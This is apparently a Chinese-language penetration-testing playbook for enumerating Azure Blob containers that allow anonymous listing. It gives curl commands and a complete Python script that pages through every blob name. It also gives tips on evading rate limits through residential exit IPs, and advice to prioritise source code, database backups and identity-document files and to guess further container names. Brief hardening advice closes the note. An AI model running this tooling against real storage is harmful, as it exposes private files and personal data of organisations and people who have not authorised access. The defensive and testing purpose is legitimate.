# Azure Blob 容器公开列举（restype=container&comp=list）枚举脚本

## 原理

Azure Storage 容器 ACL 有三种：`private` / `blob`（匿名可读单个对象）/ `container`（匿名可读 + 可列举）。
当为 `container` 时，任何匿名请求带 `?restype=container&comp=list` 都会得到 200 的
`EnumerationResults` XML：

```xml
<?xml version="1.0" encoding="utf-8"?>
<EnumerationResults ServiceEndpoint="https://<account>.blob.core.windows.net/" ContainerName="<container>">
  <Blobs>
    <Blob>
      <Name>/path/to/object.jpg</Name>
      <Properties>
        <Last-Modified>...</Last-Modified>
        <Content-Length>9828</Content-Length>
        <Content-Type>image/jpeg</Content-Type>
      </Properties>
    </Blob>
    ...
  </Blobs>
  <NextMarker>2!172!MDAwMDgz...</NextMarker>
</EnumerationResults>
```

`NextMarker` 非空即表示还有下一页，带 `&marker=<urlencoded NextMarker>` 继续拉。
`ServiceEndpoint` 属性直接暴露真实存储账户名，可用于直连 `https://<account>.blob.core.windows.net/<container>?...` 复核。

## 快速手工验证

```bash
H='https://<CDN_HOST>'          # 例：https://cdn.example.com
P='/global/pub'                # 从页面静态资源 URL 反推出的路径前缀

# 1) 单发定性：判据 = 200 + application/xml + EnumerationResults
curl -sS --noproxy '*' -D headers.txt -o list.xml \
  "$H$P/?restype=container&comp=list"
head -1 list.xml; grep -o '<Name>[^<]*</Name>' list.xml | head -5
grep -o '<NextMarker>[^<]*</NextMarker>' list.xml

# 2) 第二页（把上一步的 NextMarker URL 编码后拼上）
curl -sS --noproxy '*' -o list2.xml \
  "$H$P/?restype=container&comp=list&marker=<URLENCODED_NEXTMARKER>"

# 3) 抽样下载，证明列举出的对象可实际取用
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{content_type} %{size_download}\n' \
  "$H$P/<某个Blob路径>"
```

## 全量枚举脚本

```python
#!/usr/bin/env python3
# azure_blob_public_list_enum.py
#   usage: python3 azure_blob_public_list_enum.py <LIST_BASE_URL> [out_names.txt] [sleep_sec]
#   LIST_BASE_URL 例: https://cdn.example.com/global/pub
# 依赖: requests
import sys, time, urllib.parse, xml.etree.ElementTree as ET
import requests

def main():
    if len(sys.argv) < 2:
        print(__doc__ or "usage: azure_blob_public_list_enum.py <LIST_BASE_URL> [out] [sleep]")
        sys.exit(1)
    base = sys.argv[1].rstrip('/')
    out  = sys.argv[2] if len(sys.argv) > 2 else 'blob_names.txt'
    nap  = float(sys.argv[3]) if len(sys.argv) > 3 else 2.0

    s = requests.Session()
    s.trust_env = False           # 忽略系统代理，避免代理页造成假 200
    s.verify = False              # 目标证书链常不完整
    s.headers['User-Agent'] = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) '
                               'AppleWebKit/537.36 (KHTML, like Gecko) '
                               'Chrome/131.0.0.0 Safari/537.36')

    marker, total, size = None, 0, 0
    page = 0
    with open(out, 'w', encoding='utf-8') as f:
        while True:
            page += 1
            url = f"{base}/?restype=container&comp=list&maxresults=5000"
            if marker:
                url += "&marker=" + urllib.parse.quote(marker, safe='')
            try:
                r = s.get(url, timeout=90)
            except Exception as e:
                print(f"[!] page {page} request error: {e}  (限流常见: TLS EOF, 冷却 60-90s/换地域出口)", flush=True)
                break
            if r.status_code != 200:
                print(f"[!] page {page} HTTP {r.status_code} ct={r.headers.get('content-type')}")
                print(r.text[:500])
                break

            try:
                root = ET.fromstring(r.content)
            except ET.ParseError as e:
                print(f"[!] XML parse error: {e}; 前 300 字节: {r.content[:300]!r}")
                break

            endpoint = root.attrib.get('ServiceEndpoint', '')
            container = root.attrib.get('ContainerName', '')
            blobs = root.findall('./Blobs/Blob')
            for b in blobs:
                name = b.findtext('Name') or ''
                ln = b.findtext('Properties/Content-Length') or '0'
                lm = b.findtext('Properties/Last-Modified') or ''
                f.write(name + '\n')
                total += 1
                try:
                    size += int(ln)
                except ValueError:
                    pass
            marker = (root.findtext('NextMarker') or '').strip()
            print(f"[+] page {page}: {len(blobs)} blobs | total {total} | "
                  f"{size:,} bytes | endpoint={endpoint} container={container} | "
                  f"next={'yes' if marker else 'no'}", flush=True)
            if not blobs and not marker:
                break
            if not marker:
                break
            time.sleep(nap)

    print(f"[=] done: {total} blobs, {size:,} bytes -> {out}")

if __name__ == '__main__':
    main()
```

## 判据与常见坑

| 现象 | 含义 / 处理 |
|---|---|
| 200 + `application/xml` + `<EnumerationResults` | 容器 ACL = container，匿名列举成立 |
| 403 + `PublicAccessNotPermitted` / `AuthenticationFailed` | 未开匿名 list；转测对象级直读（随机键 404 vs 403 判定对象是否公开） |
| 404 + `ContainerNotFound` | 前缀/容器名不对，回到页面里的静态资源 URL 重新反推 |
| 200 但 HTML | 打到了前端路由或代理页；确认参数没被吃掉、加 `--noproxy '*'` |
| 连续请求 TLS EOF / 连接重置 | CDN/存储侧限流，冷却 60–90 s 或换目标地域住宅出口 |
| 只拿到 5000 条 | 忘了翻 `NextMarker`；必须循环 |
| `<NextMarker></NextMarker>` 空 | 已到最后一页 |

## 影响与后续动作

1. 导出全量对象名后按关键词分类（源码文件如 `*.php`/`*.jsp`、备份 `*.zip`/`*.sql`、办公文档 `*.xlsx`/`*.pdf`、证件类命名），
   优先取本不该被索引的文件（内部材料、遗留站点源码、发布素材）。
2. XML 的 `ServiceEndpoint` 给出账户名 → 直连 `<account>.blob.core.windows.net` 复核，
   并尝试用 CDN 上见过的路径前缀猜其它容器名（pub、assets、media、backup 等）。
3. 前端只做 301 跳到该前缀的媒体域名不单独算漏洞，根因在容器 ACL。

## 加固建议

- 容器 ACL 设为 `Blob`（仅对象级匿名读）或 `Private`，不要用 `Container`。
- 在 CDN/边缘对 `restype=container`、`comp=list`、`marker=` 等查询串直接拒绝。
- 不要把内部材料、源码、备份与对外发布素材放在同一容器。